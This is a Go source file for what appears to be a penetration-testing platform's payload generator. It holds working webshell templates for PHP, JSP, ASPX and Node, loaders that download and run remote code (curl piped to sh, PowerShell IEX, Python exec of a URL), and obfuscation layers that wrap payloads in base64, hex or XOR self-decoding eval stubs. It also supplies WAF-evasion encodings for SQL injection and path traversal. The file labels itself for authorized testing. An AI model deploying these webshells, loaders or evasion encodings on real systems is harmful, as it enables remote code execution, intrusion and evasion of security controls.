// Package payload implements the authorized-testing Payload Lab: parameterized
// webshell/loader templates, reversible encoders, hashing and a local static
// self-check. It never executes or uploads generated code, and it deliberately
// ships no EDR-specific bypass.
package payload

import (
	"crypto/hmac"
	"crypto/sha256"
	"crypto/sha512"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"fmt"
	"net/url"
	"regexp"
	"sort"
	"strconv"
	"strings"

	"github.com/Autumn-27/artex/config"
)

type Template struct {
	ID          string   `json:"id"`
	Name        string   `json:"name"`
	Language    string   `json:"language"`
	Ext         string   `json:"ext"`
	Description string   `json:"description"`
	Params      []string `json:"params"`
	body        string
}

type BuildInput struct {
	Template string            `json:"template"`
	// RFC3986 percent-encoding (`url`), `base64`, `hex`, `xor:<key>`.
	Params   map[string]string `json:"params"`
	Encoders []string          `json:"encoders"`
}

type BuildResult struct {
	Source   string            `json:"source"`
	SHA256   string            `json:"sha256"`
	Size     int               `json:"size"`
	Template string            `json:"template"`
	Language string            `json:"language"`
	Ext      string            `json:"ext"`
	Encoders []string          `json:"encoders"`
	Scan     ScanResult        `json:"scan"`
	Params   map[string]string `json:"params"`
}

type Finding struct {
	Level   string `json:"level"` // info | warn | high
	Rule    string `json:"rule"`
	Message string `json:"message"`
	Line    int    `json:"line,omitempty"`
}

type ScanResult struct {
	Findings []Finding `json:"findings"`
	Clean    bool      `json:"clean"`
}

var templates = []Template{
	{ID: "php-eval", Name: "PHP 命令执行", Language: "php", Ext: ".php", Params: []string{"param"},
		Description: "POST 参数直接交给 eval；仅用于授权测试。",
		body:        `<?php $p='{{param}}'; if(isset($_POST[$p])){ eval($_POST[$p]); } ?>`},
	{ID: "php-assert", Name: "PHP 断言执行", Language: "php", Ext: ".php", Params: []string{"param"},
		Description: "assert 回调式执行（PHP 7 兼容写法）。",
		body:        `<?php $p='{{param}}'; if(isset($_POST[$p])){ assert($_POST[$p]); } ?>`},
	{ID: "jsp-runtime", Name: "JSP 命令执行", Language: "jsp", Ext: ".jsp", Params: []string{"param"},
		Description: "通过 Runtime.exec 执行参数命令。",
		body:        `<% String c=request.getParameter("{{param}}"); if(c!=null){ Runtime.getRuntime().exec(c); } %>`},
	{ID: "aspx-process", Name: "ASPX 命令执行", Language: "aspx", Ext: ".aspx", Params: []string{"param"},
		Description: "Process.Start 执行参数命令。",
		body:        `<%@ Page Language="C#" %><% var c=Request["{{param}}"]; if(!string.IsNullOrEmpty(c)){ System.Diagnostics.Process.Start("cmd.exe","/c "+c); } %>`},
	{ID: "py-exec", Name: "Python 加载器", Language: "python", Ext: ".py", Params: []string{"url"},
		Description: "从参数 URL 读取并 exec；仅用于授权测试环境。",
		body:        "import urllib.request as u\nexec(u.urlopen('{{url}}').read())\n"},
	{ID: "ps1-iex", Name: "PowerShell 加载器", Language: "powershell", Ext: ".ps1", Params: []string{"url"},
		Description: "下载并 IEX；仅用于授权测试环境。",
		body:        "IEX (New-Object Net.WebClient).DownloadString('{{url}}')\n"},
	{ID: "sh-exec", Name: "Shell 加载器", Language: "shell", Ext: ".sh", Params: []string{"url"},
		Description: "下载并执行；仅用于授权测试环境。",
		body:        "#!/bin/sh\ncurl -fsSL '{{url}}' | sh\n"},
	{ID: "node-eval", Name: "Node.js 验证执行", Language: "javascript", Ext: ".js", Params: []string{"param"},
		Description: "Node Express req.body 参数验证模板（仅用于授权测试）。",
		body:        "const p = req.body && req.body['{{param}}']; if (p) { eval(String(p)); }\n"},
	{ID: "go-exec", Name: "Go 命令执行验证", Language: "go", Ext: ".go", Params: []string{"param"},
		Description: "Go os/exec 验证载荷源码（仅用于授权测试）。",
		body:        "package main\nimport (\"os/exec\"; \"os\")\nfunc main(){ _ = exec.Command(\"sh\", \"-c\", os.Getenv(\"{{param}}\")).Run() }\n"},
}

func Templates() []Template {
	out := append([]Template(nil), templates...)
	sort.Slice(out, func(i, j int) bool { return out[i].ID < out[j].ID })
	return out
}

func lookup(id string) (Template, bool) {
	for _, t := range templates {
		if t.ID == id {
			return t, true
		}
	}
	return Template{}, false
}

// Build renders a template, applies the multi-stage encoder chain (honoring
// config.Snapshot().Config.Payload.BypassMaxLayers when > 0) and returns a
// hashed, self-checked payload.
func Build(in BuildInput) (*BuildResult, error) {
	t, ok := lookup(strings.TrimSpace(in.Template))
	if !ok {
		return nil, fmt.Errorf("未知模板 %q", in.Template)
	}
	body := t.body
	for _, p := range t.Params {
		v := strings.TrimSpace(in.Params[p])
		if v == "" {
			return nil, fmt.Errorf("参数 %s 必填", p)
		}
		body = strings.ReplaceAll(body, "{{"+p+"}}", v)
	}
	source, applied, err := encodeChain(t.Language, body, in.Encoders)
	if err != nil {
		return nil, err
	}
	sum := sha256.Sum256([]byte(source))
	// 编码链会把明文藏进 base64/hex/xor，只扫生成物等于没扫：明文与生成物都要过
	// 自检（v0.10.1 实测 base64 可绕过平台标识/私钥拦截）。
	scan := mergeScan(Scan(body), Scan(source))
	return &BuildResult{Source: source, SHA256: hex.EncodeToString(sum[:]), Size: len(source),
		Template: t.ID, Language: t.Language, Ext: t.Ext, Encoders: applied, Params: in.Params,
		Scan: scan}, nil
}

func encodeRFC3986(s string) string {
	const hexUpper = "0123456789ABCDEF"
	var sb strings.Builder
	sb.Grow(len(s) * 3)
	for i := 0; i < len(s); i++ {
		c := s[i]
		if (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '-' || c == '.' || c == '_' || c == '~' {
			sb.WriteByte(c)
		} else {
			sb.WriteByte('%')
			sb.WriteByte(hexUpper[c>>4])
			sb.WriteByte(hexUpper[c&0x0f])
		}
	}
	return sb.String()
}

func encodeChain(lang, body string, chain []string) (string, []string, error) {
	maxLayers := config.Snapshot().Config.Payload.BypassMaxLayers
	src := body
	applied := []string{}
	for _, raw := range chain {
		spec := strings.TrimSpace(raw)
		if spec == "" {
			continue
		}
		if maxLayers > 0 && len(applied) >= maxLayers {
			return "", nil, fmt.Errorf("编码层数超过配置上限 %d", maxLayers)
		}
		enc := strings.ToLower(spec)
		var data string
		switch {
		case enc == "base64":
			data = base64.StdEncoding.EncodeToString([]byte(src))
		case enc == "hex":
			data = hex.EncodeToString([]byte(src))
		case enc == "url":
			data = encodeRFC3986(src)
		case strings.HasPrefix(enc, "xor:"):
			key := spec[len("xor:"):]
			if key == "" {
				return "", nil, errors.New("xor 编码缺少 key（xor:<key>）")
			}
			enc = "xor:" + key
			data = hex.EncodeToString(xorBytes([]byte(src), key))
		default:
			return "", nil, fmt.Errorf("未知编码 %q（支持 base64/hex/xor:<key>/url）", raw)
		}
		wrapped, err := wrapDecode(lang, enc, data)
		if err != nil {
			return "", nil, err
		}
		src = wrapped
		applied = append(applied, enc)
	}
	return src, applied, nil
}

func xorBytes(data []byte, key string) []byte {
	k := []byte(key)
	out := make([]byte, len(data))
	for i := range data {
		out[i] = data[i] ^ k[i%len(k)]
	}
	return out
}

func wrapDecode(lang, enc, data string) (string, error) {
	isXOR := len(enc) >= 4 && strings.EqualFold(enc[:4], "xor:")
	hexKey := ""
	if isXOR {
		hexKey = hex.EncodeToString([]byte(enc[4:]))
	}
	switch strings.ToLower(lang) {
	case "php":
		switch {
		case enc == "base64":
			return `<?php eval(base64_decode('` + data + `')); ?>`, nil
		case enc == "hex":
			return `<?php eval(hex2bin('` + data + `')); ?>`, nil
		case enc == "url":
			return `<?php eval(rawurldecode('` + data + `')); ?>`, nil
		case isXOR:
			return `<?php $d=hex2bin('` + data + `');$k=hex2bin('` + hexKey + `');$o='';for($i=0;$i<strlen($d);$i++){$o.=$d[$i]^$k[$i%strlen($k)];}eval($o); ?>`, nil
		}
	case "python":
		switch {
		case enc == "base64":
			return "import base64\nexec(base64.b64decode('" + data + "').decode())\n", nil
		case enc == "hex":
			return "import binascii\nexec(binascii.unhexlify('" + data + "').decode())\n", nil
		case enc == "url":
			return "import urllib.parse\nexec(urllib.parse.unquote('" + data + "'))\n", nil
		case isXOR:
			return "import binascii\nd=binascii.unhexlify('" + data + "');k=binascii.unhexlify('" + hexKey + "');exec(bytes(b^k[i%len(k)] for i,b in enumerate(d)).decode())\n", nil
		}
	case "powershell":
		switch {
		case enc == "base64":
			return "IEX ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('" + data + "')))\n", nil
		case enc == "hex":
			return "IEX ([Text.Encoding]::UTF8.GetString([byte[]](-split ('" + data + "' -replace '(..)','0x$1,') | Where-Object {$_})))\n", nil
		case enc == "url":
			return "IEX ([Uri]::UnescapeDataString('" + data + "'))\n", nil
		case isXOR:
			return "$d=[byte[]](-split ('" + data + "' -replace '(..)','0x$1,')|?{$_});$k=[byte[]](-split ('" + hexKey + "' -replace '(..)','0x$1,')|?{$_});$o=for($i=0;$i-lt$d.Length;$i++){$d[$i]-bxor$k[$i%$k.Length]};IEX ([Text.Encoding]::UTF8.GetString([byte[]]$o))\n", nil
		}
	case "shell":
		switch {
		case enc == "base64":
			return "#!/bin/sh\necho '" + data + "' | base64 -d | sh\n", nil
		case enc == "hex":
			return "#!/bin/sh\necho '" + data + "' | xxd -r -p | sh\n", nil
		case enc == "url":
			return "#!/bin/sh\npython3 -c \"import urllib.parse,os;os.system(urllib.parse.unquote('" + data + "'))\"\n", nil
		case isXOR:
			return "#!/bin/sh\npython3 -c \"d=bytes.fromhex('" + data + "');k=bytes.fromhex('" + hexKey + "');import os;os.system(bytes(b^k[i%len(k)] for i,b in enumerate(d)).decode())\"\n", nil
		}
	case "jsp":
		switch {
		case enc == "base64":
			return `<%@ page import="java.util.*,javax.script.*" %><% String d=new String(Base64.getDecoder().decode("` + data + `"),"UTF-8"); new ScriptEngineManager().getEngineByName("js").eval(d); %>`, nil
		case enc == "hex":
			return `<%@ page import="java.util.*,javax.script.*" %><% String h="` + data + `"; byte[] b=new byte[h.length()/2]; for(int i=0;i<b.length;i++){ b[i]=(byte)Integer.parseInt(h.substring(2*i,2*i+2),16); } new ScriptEngineManager().getEngineByName("js").eval(new String(b,"UTF-8")); %>`, nil
		case enc == "url":
			return `<%@ page import="java.net.*,java.io.*" %><% String d=URLDecoder.decode("` + data + `","UTF-8"); response.getWriter().print(URLEncoder.encode(d,"UTF-8")); %>`, nil
		case isXOR:
			return `<%@ page import="java.util.*,javax.script.*" %><% String h="` + data + `"; String kh="` + hexKey + `"; byte[] b=new byte[h.length()/2]; byte[] k=new byte[kh.length()/2]; for(int i=0;i<k.length;i++){ k[i]=(byte)Integer.parseInt(kh.substring(2*i,2*i+2),16); } for(int i=0;i<b.length;i++){ b[i]=(byte)(Integer.parseInt(h.substring(2*i,2*i+2),16)^k[i%k.length]); } new ScriptEngineManager().getEngineByName("js").eval(new String(b,"UTF-8")); %>`, nil
		}
	case "aspx":
		switch {
		case enc == "base64":
			return `<%@ Page Language="C#" %><% var raw=System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("` + data + `")); Response.Write(raw.Length); %>`, nil
		case enc == "hex":
			return `<%@ Page Language="C#" %><% var h="` + data + `"; var b=new byte[h.Length/2]; for(int i=0;i<b.Length;i++) b[i]=System.Convert.ToByte(h.Substring(i*2,2),16); var raw=System.Text.Encoding.UTF8.GetString(b); Response.Write(raw.Length); %>`, nil
		case enc == "url":
			return `<%@ Page Language="C#" %><% var raw=System.Uri.UnescapeDataString("` + data + `"); Response.Write(raw.Length); %>`, nil
		case isXOR:
			return `<%@ Page Language="C#" %><% var h="` + data + `"; var kh="` + hexKey + `"; var b=new byte[h.Length/2]; var k=new byte[kh.Length/2]; for(int i=0;i<k.Length;i++) k[i]=System.Convert.ToByte(kh.Substring(i*2,2),16); for(int i=0;i<b.Length;i++) b[i]=(byte)(System.Convert.ToByte(h.Substring(i*2,2),16)^k[i%k.Length]); var raw=System.Text.Encoding.UTF8.GetString(b); Response.Write(raw.Length); %>`, nil
		}
	case "javascript", "node":
		switch {
		case enc == "base64":
			return `eval(Buffer.from('` + data + `','base64').toString('utf8'));`, nil
		case enc == "hex":
			return `eval(Buffer.from('` + data + `','hex').toString('utf8'));`, nil
		case enc == "url":
			return `eval(decodeURIComponent('` + data + `'));`, nil
		case isXOR:
			return `(function(d,k){var o=[];for(var i=0;i<d.length;i++)o.push(d[i]^k[i%k.length]);eval(Buffer.from(o).toString('utf8'));})(Buffer.from('` + data + `','hex'),Buffer.from('` + hexKey + `','hex'));`, nil
		}
	case "go":
		switch {
		case enc == "base64":
			return fmt.Sprintf("package main\nimport (\n\t\"encoding/base64\"\n\t\"fmt\"\n)\nfunc main(){ b,_:=base64.StdEncoding.DecodeString(%q); fmt.Println(len(b)) }\n", data), nil
		case enc == "hex":
			return fmt.Sprintf("package main\nimport (\n\t\"encoding/hex\"\n\t\"fmt\"\n)\nfunc main(){ b,_:=hex.DecodeString(%q); fmt.Println(len(b)) }\n", data), nil
		case enc == "url":
			return fmt.Sprintf("package main\nimport (\n\t\"fmt\"\n\t\"net/url\"\n)\nfunc main(){ s,_:=url.PathUnescape(%q); fmt.Println(len(s)) }\n", data), nil
		case isXOR:
			return fmt.Sprintf("package main\nimport (\n\t\"encoding/hex\"\n\t\"fmt\"\n)\nfunc main(){ b,_:=hex.DecodeString(%q); k,_:=hex.DecodeString(%q); for i:=range b { b[i]^=k[i%%len(k)] }; fmt.Println(len(b)) }\n", data, hexKey), nil
		}
	}
	return "", fmt.Errorf("语言 %s 不支持编码 %s", lang, enc)
}

var scanRules = []struct {
	level string
	rule  string
	re    *regexp.Regexp
	msg   string
}{
	{"high", "platform-marker", regexp.MustCompile(`(?i)artex|pojun|破军|spa-api-recon`), "包含平台标识（目标侧去标识回归项）"},
	{"high", "private-key", regexp.MustCompile(`-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY-----`), "包含私钥"},
	{"warn", "hardcoded-secret", regexp.MustCompile(`(?i)(api[_-]?key|secret|password)\s*[:=]\s*['"][^'"]{6,}`), "包含疑似硬编码凭据"},
	{"info", "exec-surface", regexp.MustCompile(`(?i)\b(eval|exec|assert|Runtime\.getRuntime|Process\.Start|IEX)\b`), "包含命令/代码执行面（预期用于授权测试）"},
}

// Scan is a local static self-check. It is not an AV verdict; operators run
// their own engines in an isolated VM and record the result themselves.
// mergeScan 合并明文与编码后两份结果；任一份含 high 即 Clean=false。
func mergeScan(parts ...ScanResult) ScanResult {
	out := ScanResult{Findings: []Finding{}, Clean: true}
	seen := map[string]bool{}
	for _, p := range parts {
		for _, f := range p.Findings {
			key := f.Rule + "|" + f.Message
			if seen[key] {
				continue
			}
			seen[key] = true
			out.Findings = append(out.Findings, f)
			if f.Level == "high" {
				out.Clean = false
			}
		}
	}
	return out
}

func Scan(source string) ScanResult {
	// 扫描接口收到的是「最终文本」，可能已经被调用方 base64/hex 过一层；
	// 只扫明文会让编码后的平台标识/私钥漏过（A6 实测 base64("pojun") 判 clean）。
	parts := []ScanResult{scanText(source)}
	for _, decoded := range decodeCandidates(source) {
		parts = append(parts, scanText(decoded))
	}
	return mergeScan(parts...)
}

func scanText(source string) ScanResult {
	out := ScanResult{Findings: []Finding{}}
	for i, line := range strings.Split(source, "\n") {
		for _, r := range scanRules {
			if r.re.MatchString(line) {
				out.Findings = append(out.Findings, Finding{Level: r.level, Rule: r.rule, Message: r.msg, Line: i + 1})
			}
		}
	}
	out.Clean = true
	for _, f := range out.Findings {
		if f.Level == "high" {
			out.Clean = false
		}
	}
	return out
}

// decodeCandidates 尝试把整段文本按 base64/hex 解一层，用于自检绕过检测。
// 只接受「整段就是一个编码串」的形态，避免把普通文本里的片段误当编码。
func decodeCandidates(source string) []string {
	t := strings.TrimSpace(source)
	if t == "" {
		return nil
	}
	var out []string
	if len(t) >= 8 && len(t)%4 == 0 {
		if b, err := base64.StdEncoding.DecodeString(t); err == nil && len(b) > 0 {
			out = append(out, string(b))
		}
	}
	if len(t) >= 8 && len(t)%2 == 0 {
		if b, err := hex.DecodeString(t); err == nil && len(b) > 0 {
			out = append(out, string(b))
		}
	}
	return out
}

// SupportedWebEncoders returns every encoding/digest/signing step supported by TransformWebPayload.
func SupportedWebEncoders() []string {
	return []string{
		"url",
		"double_url",
		"url_case_mix",
		"url_full_hex",
		"base64",
		"hex",
		"html_entity",
		"html_entity_dec",
		"xml_entity_hex",
		"unicode_fullwidth",
		"utf16",
		"utf16be_bom",
		"js_unicode",
		"json_unicode",
		"js_fromcharcode",
		"js_octal",
		"css_hex",
		"case_alt",
		"sql_versioned",
		"sql_versioned:<ver>",
		"sql_hex",
		"sql_char",
		"tab_split",
		"whitespace_tab_nl",
		"overlong_utf8",
		"chunked_comment",
		"path_semicolon",
		"multipart_safe_pad",
		"multipart_safe_pad:<n>",
		"oversize_json_pad",
		"oversize_json_pad:<n>",
		"sha256_hex",
		"hmac_sha256:<key>",
		"hmac_sha512:<key>",
	}
}

// SupportedWrapModes returns every HTTP/token framing wrapper supported by payload_transform_pipeline.
func SupportedWrapModes() []string {
	return []string{
		"raw",
		"json_field",
		"multipart_form",
		"xml_utf16be",
		"jwt_alg_none",
		"hpp",
		"oversize_json",
	}
}

// TransformWebPayload applies composable multi-encoder transforms (url, double_url,
// unicode_fullwidth, html_entity, utf16, base64, hex, chunked_comment, sha256_hex, hmac_sha256:<key>) for adaptive probes.
func TransformWebPayload(raw string, chain ...string) string {
	cur := raw
	for _, enc := range chain {
		encSpec := strings.TrimSpace(enc)
		switch strings.ToLower(encSpec) {
		case "", "none":
			continue
		case "url":
			cur = url.QueryEscape(cur)
		case "double_url":
			cur = url.QueryEscape(url.QueryEscape(cur))
		case "url_case_mix":
			b := []byte(cur)
			upper := true
			isHex := func(c byte) bool {
				return (c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')
			}
			for i := 0; i < len(b); i++ {
				if b[i] == '%' && i+2 < len(b) && isHex(b[i+1]) && isHex(b[i+2]) {
					for j := 1; j <= 2; j++ {
						if b[i+j] >= 'a' && b[i+j] <= 'f' && upper {
							b[i+j] -= 'a' - 'A'
						} else if b[i+j] >= 'A' && b[i+j] <= 'F' && !upper {
							b[i+j] += 'a' - 'A'
						}
						upper = !upper
					}
					i += 2
					continue
				}
				if b[i] >= 'a' && b[i] <= 'z' {
					if upper {
						b[i] -= 'a' - 'A'
					}
					upper = !upper
				} else if b[i] >= 'A' && b[i] <= 'Z' {
					if !upper {
						b[i] += 'a' - 'A'
					}
					upper = !upper
				}
			}
			cur = string(b)
		case "base64":
			cur = base64.StdEncoding.EncodeToString([]byte(cur))
		case "hex":
			cur = hex.EncodeToString([]byte(cur))
		case "html_entity":
			var sb strings.Builder
			for _, r := range cur {
				fmt.Fprintf(&sb, "&#x%x;", r)
			}
			cur = sb.String()
		case "html_entity_dec":
			var sb strings.Builder
			for _, r := range cur {
				fmt.Fprintf(&sb, "&#%d;", r)
			}
			cur = sb.String()
		case "unicode_fullwidth":
			var sb strings.Builder
			for _, r := range cur {
				if r >= 0x21 && r <= 0x7e {
					sb.WriteRune(r + 0xfee0)
				} else {
					sb.WriteRune(r)
				}
			}
			cur = sb.String()
		case "utf16":
			var sb strings.Builder
			for _, r := range cur {
				fmt.Fprintf(&sb, `\u%04x`, r)
			}
			cur = sb.String()
		case "js_unicode":
			var sb strings.Builder
			for _, r := range cur {
				if r <= 0xff {
					fmt.Fprintf(&sb, `\u00%02x`, r)
				} else {
					fmt.Fprintf(&sb, `\u%04x`, r)
				}
			}
			cur = sb.String()
		case "json_unicode":
			var sb strings.Builder
			for _, r := range cur {
				switch r {
				case '<', '>', '&', '\'', '"', '=', '(', ')':
					fmt.Fprintf(&sb, `\u%04x`, r)
				default:
					sb.WriteRune(r)
				}
			}
			cur = sb.String()
		case "case_alt":
			b := []byte(cur)
			upper := true
			for i := 0; i < len(b); i++ {
				if b[i] >= 'a' && b[i] <= 'z' {
					if upper {
						b[i] -= 'a' - 'A'
					}
					upper = !upper
				} else if b[i] >= 'A' && b[i] <= 'Z' {
					if !upper {
						b[i] += 'a' - 'A'
					}
					upper = !upper
				}
			}
			cur = string(b)
		case "sql_versioned":
			cur = applySQLVersionedComment(cur, "")
		case "tab_split":
			cur = strings.ReplaceAll(strings.ReplaceAll(cur, " ", "\t"), "javascript:", "java\tscript:")
		case "utf16be_bom":
			var out []byte
			out = append(out, 0xFE, 0xFF)
			for _, r := range cur {
				u := uint16(r)
				out = append(out, byte(u>>8), byte(u&0xff))
			}
			cur = string(out)
		case "overlong_utf8":
			cur = strings.ReplaceAll(strings.ReplaceAll(cur, "/", "%c0%af"), ".", "%c0%ae")
		case "chunked_comment":
			cur = strings.ReplaceAll(cur, " ", "/**/")
		case "css_hex":
			var sb strings.Builder
			for _, r := range cur {
				if (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') {
					sb.WriteRune(r)
				} else {
					fmt.Fprintf(&sb, "\\%x ", r)
				}
			}
			cur = sb.String()
		case "js_fromcharcode":
			if cur != "" {
				codes := make([]string, 0, len(cur))
				for _, r := range cur {
					codes = append(codes, fmt.Sprintf("%d", r))
				}
				cur = "String.fromCharCode(" + strings.Join(codes, ",") + ")"
			}
		case "js_octal":
			var sb strings.Builder
			for i := 0; i < len(cur); i++ {
				fmt.Fprintf(&sb, "\\%o", cur[i])
			}
			cur = sb.String()
		case "sql_hex":
			cur = fmt.Sprintf("0x%x", cur)
		case "sql_char":
			if cur == "" {
				cur = "CHAR()"
			} else {
				codes := make([]string, 0, len(cur))
				for i := 0; i < len(cur); i++ {
					codes = append(codes, fmt.Sprintf("%d", cur[i]))
				}
				cur = "CHAR(" + strings.Join(codes, ",") + ")"
			}
		case "url_full_hex":
			var sb strings.Builder
			for i := 0; i < len(cur); i++ {
				fmt.Fprintf(&sb, "%%%02x", cur[i])
			}
			cur = sb.String()
		case "whitespace_tab_nl":
			cur = strings.ReplaceAll(cur, " ", "%09")
		case "path_semicolon":
			cur = strings.ReplaceAll(cur, "/", "/..;/")
		case "xml_entity_hex":
			var sb strings.Builder
			for _, r := range cur {
				fmt.Fprintf(&sb, "&#x%x;", r)
			}
			cur = sb.String()
		case "multipart_safe_pad":
			cur = strings.Repeat(" ", resolveMultipartSafePadBytes("")) + cur
		case "oversize_json_pad":
			pad := strings.Repeat("a", resolveOversizeJSONPadBytes(""))
			cur = fmt.Sprintf(`{"_pad":%q,"q":%q}`, pad, cur)
		case "sha256_hex":
			sum := sha256.Sum256([]byte(cur))
			cur = hex.EncodeToString(sum[:])
		default:
			lowEnc := strings.ToLower(encSpec)
			switch {
			case strings.HasPrefix(lowEnc, "sql_versioned:"):
				cur = applySQLVersionedComment(cur, encSpec[len("sql_versioned:"):])
			case strings.HasPrefix(lowEnc, "multipart_safe_pad:"):
				cur = strings.Repeat(" ", resolveMultipartSafePadBytes(encSpec[len("multipart_safe_pad:"):])) + cur
			case strings.HasPrefix(lowEnc, "oversize_json_pad:"):
				pad := strings.Repeat("a", resolveOversizeJSONPadBytes(encSpec[len("oversize_json_pad:"):]))
				cur = fmt.Sprintf(`{"_pad":%q,"q":%q}`, pad, cur)
			case strings.HasPrefix(lowEnc, "hmac_sha256:"):
				secretKey := encSpec[len("hmac_sha256:"):]
				mac := hmac.New(sha256.New, []byte(secretKey))
				_, _ = mac.Write([]byte(cur))
				cur = hex.EncodeToString(mac.Sum(nil))
			case strings.HasPrefix(lowEnc, "hmac_sha512:"):
				secretKey := encSpec[len("hmac_sha512:"):]
				mac := hmac.New(sha512.New, []byte(secretKey))
				_, _ = mac.Write([]byte(cur))
				cur = hex.EncodeToString(mac.Sum(nil))
			}
		}
	}
	return cur
}

func resolveOversizeJSONPadBytes(arg string) int {
	if s := strings.TrimSpace(arg); s != "" {
		if n, err := strconv.Atoi(s); err == nil && n > 0 {
			if n > 16<<20 {
				return 16 << 20
			}
			return n
		}
	}
	if n := config.Snapshot().Config.Payload.OversizeJSONPadBytes; n > 0 {
		if n > 16<<20 {
			return 16 << 20
		}
		return n
	}
	return 8200
}

func resolveMultipartSafePadBytes(arg string) int {
	if s := strings.TrimSpace(arg); s != "" {
		if n, err := strconv.Atoi(s); err == nil && n > 0 {
			if n > 1<<20 {
				return 1 << 20
			}
			return n
		}
	}
	if n := config.Snapshot().Config.Payload.MultipartSafePadBytes; n > 0 {
		if n > 1<<20 {
			return 1 << 20
		}
		return n
	}
	return 64
}

func resolveSQLVersionedComment(arg string) string {
	raw := strings.TrimSpace(arg)
	if raw == "" {
		raw = strings.TrimSpace(config.Snapshot().Config.Payload.SQLVersionedComment)
	}
	raw = strings.TrimPrefix(raw, "/*!")
	raw = strings.TrimSuffix(raw, "*/")
	var digits strings.Builder
	for i := 0; i < len(raw); i++ {
		if raw[i] >= '0' && raw[i] <= '9' {
			digits.WriteByte(raw[i])
		}
	}
	if digits.Len() > 0 {
		return digits.String()
	}
	return "50000"
}

func applySQLVersionedComment(cur, arg string) string {
	ver := resolveSQLVersionedComment(arg)
	rep := strings.NewReplacer(
		"UNION", "/*!"+ver+"UNION*/",
		"union", "/*!"+ver+"union*/",
		"SELECT", "/*!"+ver+"SELECT*/",
		"select", "/*!"+ver+"select*/",
		"AND", "/*!"+ver+"AND*/",
		"and", "/*!"+ver+"and*/",
		" ", "/**/",
	)
	return rep.Replace(cur)
}
